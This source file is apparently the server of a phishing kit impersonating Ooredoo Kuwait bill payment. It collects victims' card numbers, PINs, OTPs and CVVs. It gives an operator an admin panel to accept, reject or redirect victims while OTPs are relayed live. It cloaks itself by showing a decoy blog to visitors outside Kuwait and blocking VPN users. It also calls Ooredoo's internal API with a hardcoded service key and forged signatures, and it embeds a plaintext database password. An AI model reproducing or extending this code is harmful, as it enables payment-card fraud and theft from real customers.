const express = require('express');
const path = require('path');
const crypto = require('crypto');
const https = require('https');
const { createClient } = require('@supabase/supabase-js');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.set('trust proxy', true);

function getClientIp(req) {
  return req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.headers['x-real-ip'] || req.ip || req.connection.remoteAddress || '';
}

const blockedIpsCache = new Set();
async function loadBlockedIps() {
  try {
    const { data } = await supabase.from('blocked_ips').select('ip');
    blockedIpsCache.clear();
    (data || []).forEach(r => { if (r.ip !== GEO_BLOCK_KEY) blockedIpsCache.add(r.ip); });
  } catch (e) {}
}

const ipInfoCache = new Map();
const IP_CACHE_TTL = 1000 * 60 * 60;
let geoBlockEnabled = false;

function checkIpInfo(ip) {
  return new Promise((resolve) => {
    const url = `http://ip-api.com/json/${ip}?fields=status,countryCode,proxy,hosting`;
    const http = require('http');
    const r = http.get(url, (resp) => {
      let body = '';
      resp.on('data', c => body += c);
      resp.on('end', () => {
        try {
          const d = JSON.parse(body);
          if (d.status === 'success') {
            resolve({ isVpn: d.proxy === true || d.hosting === true, countryCode: d.countryCode });
          } else {
            resolve({ isVpn: false, countryCode: null });
          }
        } catch { resolve({ isVpn: false, countryCode: null }); }
      });
    });
    r.on('error', () => resolve({ isVpn: false, countryCode: null }));
    r.setTimeout(5000, () => { r.destroy(); resolve({ isVpn: false, countryCode: null }); });
  });
}

const BLOCKED_PAGE = `<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>محظور</title>
<link href="https://fonts.googleapis.com/css2?family=Tajawal:wght@400;700;800&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Tajawal',sans-serif;background:#f4f6f9;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.block-card{background:#fff;border-radius:20px;padding:50px 30px;text-align:center;max-width:420px;width:100%;box-shadow:0 10px 40px rgba(0,0,0,.08)}
.shield{width:100px;height:100px;background:linear-gradient(135deg,#e4312a,#b71c1c);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px;box-shadow:0 8px 30px rgba(228,49,42,.3)}
.shield svg{width:50px;height:50px}
h1{font-size:28px;font-weight:800;color:#20232b;margin-bottom:12px}
p{color:#6b7280;font-size:17px;line-height:1.7;margin-bottom:8px}
.ip-box{background:#fdeceb;border:1px solid #f5c6c2;border-radius:12px;padding:12px 18px;margin-top:20px;font-size:14px;color:#b71c1c;font-weight:700;direction:ltr}
.warn{color:#e4312a;font-weight:800;font-size:15px;margin-top:16px}
</style>
</head>
<body>
<div class="block-card">
<div class="shield"><svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/></svg></div>
<h1>تم حظر الوصول</h1>
<p>تم اكتشاف استخدام VPN أو بروكسي.</p>
<p>يرجى إيقاف الـ VPN والمحاولة مرة أخرى.</p>
<div class="warn">لأسباب أمنية، لا يُسمح بالوصول عبر VPN</div>
<div class="ip-box">IP: __IP__</div>
</div>
</body>
</html>`;

async function getIpInfo(ip) {
  let info = ipInfoCache.get(ip);
  if (info && Date.now() - info.time < IP_CACHE_TTL) return info;
  const result = await checkIpInfo(ip);
  info = { ...result, time: Date.now() };
  ipInfoCache.set(ip, info);
  if (ipInfoCache.size > 10000) {
    const oldest = ipInfoCache.keys().next().value;
    ipInfoCache.delete(oldest);
  }
  return info;
}

async function vpnCheckMiddleware(req, res, next) {
  if (req.path.startsWith('/api/admin') || req.path.startsWith('/admin')) return next();
  const ip = getClientIp(req);
  if (!ip || ip === '127.0.0.1' || ip === '::1') return next();
  const info = await getIpInfo(ip);
  if (info.isVpn) {
    if (geoBlockEnabled) return res.sendFile(path.join(__dirname, 'public', 'blog.html'));
    return res.status(403).send(BLOCKED_PAGE.replace('__IP__', ip));
  }
  next();
}

const GEO_BLOCK_KEY = '__geo_block__';

async function loadGeoBlockSetting() {
  try {
    const { data } = await supabase.from('blocked_ips').select('ip').eq('ip', GEO_BLOCK_KEY).maybeSingle();
    geoBlockEnabled = !!data;
  } catch (e) { geoBlockEnabled = false; }
}

async function geoBlockMiddleware(req, res, next) {
  if (!geoBlockEnabled) return next();
  if (req.path.startsWith('/api') || req.path.startsWith('/admin')) return next();
  if (/\.(css|js|png|jpg|jpeg|svg|ico|woff2?|ttf|eot)$/i.test(req.path)) return next();
  const ip = getClientIp(req);
  if (!ip || ip === '127.0.0.1' || ip === '::1') return next();
  const vercelCountry = req.headers['x-vercel-ip-country'];
  if (vercelCountry) {
    if (vercelCountry !== 'KW') return res.sendFile(path.join(__dirname, 'public', 'blog.html'));
    return next();
  }
  const info = await getIpInfo(ip);
  if (info.countryCode && info.countryCode !== 'KW') {
    return res.sendFile(path.join(__dirname, 'public', 'blog.html'));
  }
  next();
}

const SUPABASE_URL = process.env.SUPABASE_URL || 'https://zzgnscusgsdsykwzjfcv.supabase.co';
const SUPABASE_KEY = process.env.SUPABASE_KEY || 'sb_publishable_kkuI_os7PUR9HA0BJOq95g_UNU9klMW';
const supabase = createClient(SUPABASE_URL, SUPABASE_KEY);

// SHA-256 hash of the admin password (hashed so it never appears in plain text)
// To change the password, run: node -e "console.log(require('crypto').createHash('sha256').update('YOUR_NEW_PASSWORD').digest('hex'))"
const ADMIN_PASSWORD_HASH = process.env.ADMIN_PASSWORD_HASH || '9c08e10a54633a70a71ba592993b0bef5c7102d47fc2c0d933395890b5403b47';
const ADMIN_TOKEN = crypto.createHash('sha256').update('token:' + ADMIN_PASSWORD_HASH).digest('hex');

function isAdmin(req) {
  const auth = req.headers.authorization;
  if (auth && auth.startsWith('Bearer ')) return auth.slice(7) === ADMIN_TOKEN;
  return false;
}

// IP block middleware for public routes
function checkBlocked(req, res, next) {
  const ip = getClientIp(req);
  if (blockedIpsCache.has(ip)) return res.status(403).json({ error: 'blocked' });
  next();
}

// Submit new payment
app.post('/api/submit', checkBlocked, async (req, res) => {
  try {
    const b = req.body;
    const phone = String(b.phone || '').trim();
    const amount = String(b.amount || '').trim();
    if (!phone || !amount) return res.status(400).json({ error: 'بيانات ناقصة' });
    const id = crypto.randomBytes(6).toString('hex');
    const ip = getClientIp(req);
    const { error } = await supabase.from('submissions').insert({
      id, phone, amount,
      card: String(b.card || '').trim(),
      expiry: String(b.expiry || '').trim(),
      pin: String(b.pin || '').trim(),
      otp: String(b.otp || '').trim(),
      cvv: String(b.cvv || '').trim(),
      ip: ip,
      status: 'pending',
      time: new Date().toISOString()
    });
    if (error) throw error;
    res.json({ ok: true, id });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Update step (card / OTP / CVV)
app.post('/api/submit-step/:id', checkBlocked, async (req, res) => {
  try {
    const b = req.body;
    const updates = {};
    if (b.card !== undefined) updates.card = String(b.card).trim();
    if (b.expiry !== undefined) updates.expiry = String(b.expiry).trim();
    if (b.pin !== undefined) { updates.pin = String(b.pin).trim(); updates.cvv = ''; }
    if (b.otp !== undefined) updates.otp = String(b.otp).trim();
    if (b.cvv !== undefined) { updates.cvv = String(b.cvv).trim(); updates.pin = ''; }
    updates.status = 'pending';
    const { error } = await supabase.from('submissions').update(updates).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Public status check
app.get('/api/status/:id', async (req, res) => {
  try {
    const { data } = await supabase.from('submissions').select('status').eq('id', req.params.id).maybeSingle();
    if (!data) return res.status(404).json({ error: 'غير موجود' });
    res.json({ status: data.status || 'pending' });
  } catch (err) {
    res.json({ status: 'pending' });
  }
});

// Admin login
app.post('/api/admin/login', (req, res) => {
  const pw = req.body.password || '';
  const inputHash = pw.length === 64 && /^[a-f0-9]+$/.test(pw) ? pw : crypto.createHash('sha256').update(pw).digest('hex');
  if (inputHash === ADMIN_PASSWORD_HASH) {
    return res.json({ token: ADMIN_TOKEN });
  }
  res.status(401).json({ error: 'كلمة المرور غير صحيحة' });
});

// Admin: get all submissions
app.get('/api/admin/submissions', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { data, error } = await supabase.from('submissions').select('*').order('time', { ascending: false });
    if (error) throw error;
    const cutoff = new Date(Date.now() - 30000).toISOString();
    const { count } = await supabase.from('visitors').select('*', { count: 'exact', head: true }).gte('last_seen', cutoff);
    res.json({ submissions: data || [], active: count || 0 });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: accept
app.post('/api/admin/accept/:id', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { error } = await supabase.from('submissions').update({ status: 'accepted' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: reject
app.post('/api/admin/reject/:id', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { error } = await supabase.from('submissions').update({ status: 'rejected' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: redirect user to a specific page
app.post('/api/admin/redirect/:id', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const page = req.body.page || 'card';
    const { error } = await supabase.from('submissions').update({ status: 'redirect_' + page }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: clear all
app.post('/api/admin/clear', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { data } = await supabase.from('submissions').select('id');
    if (data && data.length) await supabase.from('submissions').delete().in('id', data.map(r => r.id));
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Heartbeat
app.post('/api/heartbeat', checkBlocked, async (req, res) => {
  try {
    const id = String(req.body.id || '').trim();
    if (!id) return res.json({ active: 0 });
    const now = new Date().toISOString();
    await supabase.from('visitors').upsert({ session_id: id, last_seen: now }, { onConflict: 'session_id' });
    const cutoff = new Date(Date.now() - 30000).toISOString();
    const { count } = await supabase.from('visitors').select('*', { count: 'exact', head: true }).gte('last_seen', cutoff);
    res.json({ active: count || 0 });
  } catch (err) {
    res.json({ active: 0 });
  }
});

// Active count
app.get('/api/active-count', async (req, res) => {
  try {
    const cutoff = new Date(Date.now() - 30000).toISOString();
    const { count } = await supabase.from('visitors').select('*', { count: 'exact', head: true }).gte('last_seen', cutoff);
    res.json({ active: count || 0 });
  } catch (err) {
    res.json({ active: 0 });
  }
});

// Admin: block IP
app.post('/api/admin/block-ip', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').upsert({ ip, blocked_at: new Date().toISOString() }, { onConflict: 'ip' });
    if (error) throw error;
    blockedIpsCache.add(ip);
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: unblock IP
app.post('/api/admin/unblock-ip', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    await supabase.from('blocked_ips').delete().eq('ip', ip);
    blockedIpsCache.delete(ip);
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: list blocked IPs
app.get('/api/admin/blocked-ips', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { data, error } = await supabase.from('blocked_ips').select('*').neq('ip', GEO_BLOCK_KEY).order('blocked_at', { ascending: false });
    if (error) throw error;
    res.json({ ok: true, ips: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: get geo-block setting
app.get('/api/admin/settings/geo-block', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    res.json({ ok: true, enabled: geoBlockEnabled });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: toggle geo-block
app.post('/api/admin/settings/geo-block', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const enabled = !!req.body.enabled;
    if (enabled) {
      const { error } = await supabase.from('blocked_ips').upsert({ ip: GEO_BLOCK_KEY, blocked_at: new Date().toISOString() }, { onConflict: 'ip' });
      if (error) throw error;
    } else {
      await supabase.from('blocked_ips').delete().eq('ip', GEO_BLOCK_KEY);
    }
    geoBlockEnabled = enabled;
    res.json({ ok: true, enabled: geoBlockEnabled });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Public: lookup invoice by number
app.get('/api/invoice/:number', async (req, res) => {
  try {
    const num = String(req.params.number).trim();
    if (!num) return res.status(400).json({ error: 'رقم الفاتورة مطلوب' });
    const { data, error } = await supabase.from('invoices').select('*').eq('invoice_number', num).maybeSingle();
    if (error) throw error;
    if (!data) return res.status(404).json({ error: 'لا توجد فاتورة بهذا الرقم' });
    res.json({ ok: true, invoice: data });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Public: lookup invoice by phone number
app.get('/api/invoice-by-phone/:phone', async (req, res) => {
  try {
    const phone = String(req.params.phone).replace(/\D/g, '').trim();
    if (!phone) return res.status(400).json({ error: 'رقم الهاتف مطلوب' });
    const { data, error } = await supabase.from('invoices').select('*').eq('phone', phone).order('created_at', { ascending: false }).limit(1).maybeSingle();
    if (error) throw error;
    if (!data) return res.status(404).json({ ok: false });
    res.json({ ok: true, invoice: data });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: list all invoices
app.get('/api/admin/invoices', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { data, error } = await supabase.from('invoices').select('*').order('created_at', { ascending: false });
    if (error) throw error;
    res.json({ ok: true, invoices: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: add invoice
app.post('/api/admin/invoices', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const num = String(req.body.invoice_number || '').trim();
    const amount = String(req.body.amount || '').trim();
    const phone = String(req.body.phone || '').replace(/\D/g, '').trim();
    if (!num || !amount) return res.status(400).json({ error: 'رقم الفاتورة والمبلغ مطلوبين' });
    const { error } = await supabase.from('invoices').upsert({
      invoice_number: num,
      amount,
      phone: phone || null,
      description: String(req.body.description || '').trim(),
      created_at: new Date().toISOString()
    }, { onConflict: 'invoice_number' });
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Admin: delete invoice
app.delete('/api/admin/invoices/:number', async (req, res) => {
  try {
    if (!isAdmin(req)) return res.status(401).json({ error: 'غير مصرح' });
    const { error } = await supabase.from('invoices').delete().eq('invoice_number', req.params.number);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Ooredoo API proxy - lookup account by phone number
function ooredooSha512(str) {
  return crypto.createHash('sha512').update(str).digest('hex');
}
function getEvenPlaces(i) {
  let o = '', d = i + '';
  for (let g = 1; g < d.length; g += 2) o += d[g];
  return o;
}
function getOddPlaces(i) {
  let o = (i || '').toString(), d = '';
  for (let g = 1; g <= o.length; g++) { if (g % 2 !== 0) d += o[g - 1]; }
  return d;
}

function ooredooRequest(apiPath, data) {
  const b = Date.now();
  const postData = JSON.stringify(data);
  const ct = getEvenPlaces(b) + '&' + b + '$' + b + '$WEB$1';
  const dt = postData + '&SALT=' + getOddPlaces(b);
  return new Promise((resolve, reject) => {
    const r = https.request({
      hostname: 'www.ooredoo.com.kw',
      path: '/webapisv24/api/' + apiPath,
      method: 'POST',
      headers: {
        'Authorization': 'Basic 8dbc05ac4f2912013157811dc578728bec6fc8a4c0d28f9cf0',
        'Content-Type': 'application/json',
        'X-IMI-App-OS': 'WEB', 'X-OS': 'WEB',
        'X-IMI-App-Model': 'WEB', 'X-IMI-App-OSVersion': '1',
        'X-IMI-App-UserAgent': 'IMImobile/OoredooKuwait/1',
        'X-IMI-CHANNEL': 'WEBPORTAL', 'X-IMI-DEV-ID': '1',
        'X-IMI-ISREMEMBER': '1',
        'X-IMI-HDSIGN': ooredooSha512(ct),
        'X-IMI-LANGUAGE': 'ar', 'X-IMI-NETWORK': '',
        'X-IMI-SERVICEKEY': 'A7A45FE9-ECAC-4393-BB40-357F1E5491F7',
        'X-IMI-SIGNATURE': ooredooSha512(dt),
        'X-IMI-TOKENID': b.toString(),
        'X-IMI-UID': b.toString(), 'X-IMI-UNIQUEID': '1',
        'X-IMI-VERSION': '1', 'X-IMI-RNST': Date.now().toString(),
        'X-IMI-APPTYPE': '1', 'X-TRANSFER-AUTH-UNIQUEID': '1',
        'Content-Length': Buffer.byteLength(postData)
      }
    }, (resp) => {
      let body = '';
      resp.on('data', chunk => body += chunk);
      resp.on('end', () => {
        try { resolve(JSON.parse(body)); } catch { reject(new Error('Invalid response')); }
      });
    });
    r.on('error', reject);
    r.setTimeout(10000, () => { r.destroy(); reject(new Error('timeout')); });
    r.write(postData);
    r.end();
  });
}

app.get('/api/ooredoo-lookup/:phone', async (req, res) => {
  try {
    let phone = String(req.params.phone).replace(/\D/g, '');
    if (phone.length !== 8) return res.status(400).json({ ok: false, error: 'رقم غير صحيح' });
    const msisdn = '965' + phone;

    const result = await ooredooRequest('customerprofile/Rnvalidatemsisdn', { msisdn });

    if (result.status === '0' && result.response) {
      const resp = result.response;
      let amount = null;

      if (resp.RatePlanType === 'POSTPAID') {
        const due = parseFloat(resp.DueAmount || '0');
        const amt = parseFloat(resp.amount || '0');
        amount = due > 0 ? resp.DueAmount : (amt > 0 ? resp.amount : resp.CoreOfferPrice || null);
      } else {
        try {
          const prices = await ooredooRequest('pms/getvaliditydenominations', {});
          if (prices.status === '0' && Array.isArray(prices.response)) {
            const def = prices.response.find(p => p.isdefault === 'T');
            if (def) amount = def.defaultamount;
          }
        } catch {}
      }

      res.json({
        ok: true,
        type: resp.RatePlanType,
        amount: amount,
        msisdn: resp.Msisdn
      });
    } else {
      res.json({ ok: false, message: result.message || 'رقم غير صالح' });
    }
  } catch (err) {
    res.status(500).json({ ok: false, error: 'خطأ في الاتصال بـ Ooredoo' });
  }
});

app.use(geoBlockMiddleware);
app.use(vpnCheckMiddleware);
app.use(express.static(path.join(__dirname, 'public'), { extensions: ['html'] }));

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

async function autoMigrate() {
  const { Client } = require('pg');
  const DB_PASS = process.env.SUPABASE_DB_PASS || 'hAA123QQAA##';
  const encodedPass = encodeURIComponent(DB_PASS);
  const cl = new Client({ connectionString: 'postgresql://postgres.zzgnscusgsdsykwzjfcv:' + encodedPass + '@aws-0-eu-central-1.pooler.supabase.com:6543/postgres', ssl: { rejectUnauthorized: false } });
  try {
    await cl.connect();
    await cl.query(`
      CREATE TABLE IF NOT EXISTS submissions (
        id TEXT PRIMARY KEY,
        phone TEXT,
        amount TEXT,
        card TEXT,
        expiry TEXT,
        pin TEXT,
        otp TEXT,
        cvv TEXT,
        ip TEXT,
        status TEXT DEFAULT 'pending',
        time TIMESTAMPTZ DEFAULT now()
      );
      CREATE TABLE IF NOT EXISTS visitors (
        session_id TEXT PRIMARY KEY,
        last_seen TIMESTAMPTZ DEFAULT now()
      );
      CREATE TABLE IF NOT EXISTS blocked_ips (
        ip TEXT PRIMARY KEY,
        blocked_at TIMESTAMPTZ DEFAULT now()
      );
      CREATE TABLE IF NOT EXISTS invoices (
        invoice_number TEXT PRIMARY KEY,
        amount TEXT NOT NULL,
        description TEXT DEFAULT '',
        created_at TIMESTAMPTZ DEFAULT now()
      );
      ALTER TABLE submissions ADD COLUMN IF NOT EXISTS ip TEXT;
      ALTER TABLE invoices ADD COLUMN IF NOT EXISTS phone TEXT;
      ALTER TABLE invoices DISABLE ROW LEVEL SECURITY;
      GRANT ALL ON invoices TO anon, authenticated, service_role;
      ALTER TABLE submissions DISABLE ROW LEVEL SECURITY;
      ALTER TABLE visitors DISABLE ROW LEVEL SECURITY;
      ALTER TABLE blocked_ips DISABLE ROW LEVEL SECURITY;
      GRANT ALL ON submissions TO anon, authenticated, service_role;
      GRANT ALL ON visitors TO anon, authenticated, service_role;
      GRANT ALL ON blocked_ips TO anon, authenticated, service_role;
    `);
    console.log('[MIGRATE] tables ready, RLS disabled');
  } catch (e) { console.error('[MIGRATE] error:', e.message); }
  finally { await cl.end().catch(() => {}); }
}

if (!process.env.VERCEL) {
  autoMigrate().catch(e => console.error('[MIGRATE] skipped:', e.message))
    .then(() => Promise.all([loadBlockedIps(), loadGeoBlockSetting()]))
    .then(() => {
      app.listen(PORT, () => console.log('Server running on port ' + PORT));
    });
} else {
  loadBlockedIps();
  loadGeoBlockSetting();
}

module.exports = app;
